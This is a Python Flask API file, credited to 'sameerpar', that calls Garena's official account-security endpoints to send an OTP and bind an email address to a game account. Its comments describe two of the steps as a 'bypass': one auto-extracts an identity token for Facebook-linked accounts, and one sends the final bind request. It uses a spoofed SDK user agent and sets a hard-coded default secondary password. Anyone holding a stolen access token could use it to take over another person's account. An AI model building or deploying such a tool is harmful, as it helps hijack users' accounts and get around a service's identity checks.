from flask import Flask, request, jsonify
import requests
import time

app = Flask(__name__)

# Credits: sameerpar
# Ye API sidha Garena ke official endpoints se connect hogi
GARENA_BASE = "https://100067.connect.garena.com"

def get_ga_headers():
    return {
        "User-Agent": "GarenaMSDK/4.0.35 (Android; 11; sameerpar_bypass)",
        "Content-Type": "application/x-www-form-urlencoded",
        "X-GA-SDK-VERSION": "4.0.35",
        "Connection": "keep-alive"
    }

@app.route('/api/send-otp', methods=['GET', 'POST'])
def send_otp():
    data = request.args if request.method == 'GET' else request.form
    token = data.get('access_token')
    email = data.get('email')
    
    if not token or not email:
        return jsonify({"success": False, "message": "token aur email zaroori hai"}), 400

    payload = {
        "email": email,
        "access_token": token,
        "app_id": "100067",
        "region": "BD",
        "locale": "en_PK"
    }
    
    try:
        r = requests.post(f"{GARENA_BASE}/game/account_security/bind:send_otp", data=payload, headers=get_ga_headers())
        res = r.json()
        if res.get("result") == 0:
            return jsonify({"success": True, "message": "OTP sent successfully! Check your email."})
        return jsonify({"success": False, "message": res.get("error", "Failed")}), 400
    except Exception as e:
        return jsonify({"success": False, "message": str(e)}), 500

@app.route('/api/bind', methods=['GET', 'POST'])
def bind_email():
    data = request.args if request.method == 'GET' else request.form
    token = data.get('access_token')
    email = data.get('email')
    otp = data.get('otp')
    sec_pass = data.get('secondary_password', 'sameerpar123a') # Default password

    if not token or not email or not otp:
        return jsonify({"success": False, "message": "Parameters missing"}), 400

    headers = get_ga_headers()

    try:
        # STEP 1: Auto-Extract Identity Token (Bypass for FB)
        id_res = requests.post(f"{GARENA_BASE}/game/account_security/bind:verify_identity", 
                               data={"access_token": token, "app_id": "100067", "region": "BD"}, headers=headers).json()
        id_token = id_res.get("identity_token", "")

        # STEP 2: Verify OTP and get Verifier Token
        v_res = requests.post(f"{GARENA_BASE}/game/account_security/bind:verify_otp", 
                               data={"email": email, "otp": otp, "access_token": token, "region": "BD"}, headers=headers).json()
        v_token = v_res.get("verifier_token")

        if not v_token:
            return jsonify({"success": False, "message": "OTP Invalid or Expired", "raw": v_res})

        # STEP 3: Final Bind Request (The bypass)
        final_payload = {
            "email": email,
            "password": sec_pass,
            "app_id": "100067",
            "access_token": token,
            "verifier_token": v_token,
            "identity_token": id_token,
            "region": "BD",
            "locale": "en_PK",
            "bind_type": "1",
            "reg_source": "facebook",
            "grant_type": "bind"
        }
        
        rf = requests.post(f"{GARENA_BASE}/game/account_security/bind:create_bind_request", data=final_payload, headers=headers)
        res_final = rf.json()

        if res_final.get("result") == 0:
            return jsonify({"success": True, "message": "Email bound successfully! Secured by sameerpar."})
        return jsonify({"success": False, "message": res_final.get("error", "error_params"), "raw": res_final})

    except Exception as e:
        return jsonify({"success": False, "message": str(e)}), 500

@app.route('/api/cancel', methods=['GET'])
def cancel_request():
    token = request.args.get('access_token')
    requests.post(f"{GARENA_BASE}/game/account_security/bind:cancel_request", data={"access_token": token, "app_id": "100067"}, headers=get_ga_headers())
    return jsonify({"success": True, "message": "Pending request cancelled!"})

def handler(event, context):
    return app(event, context)
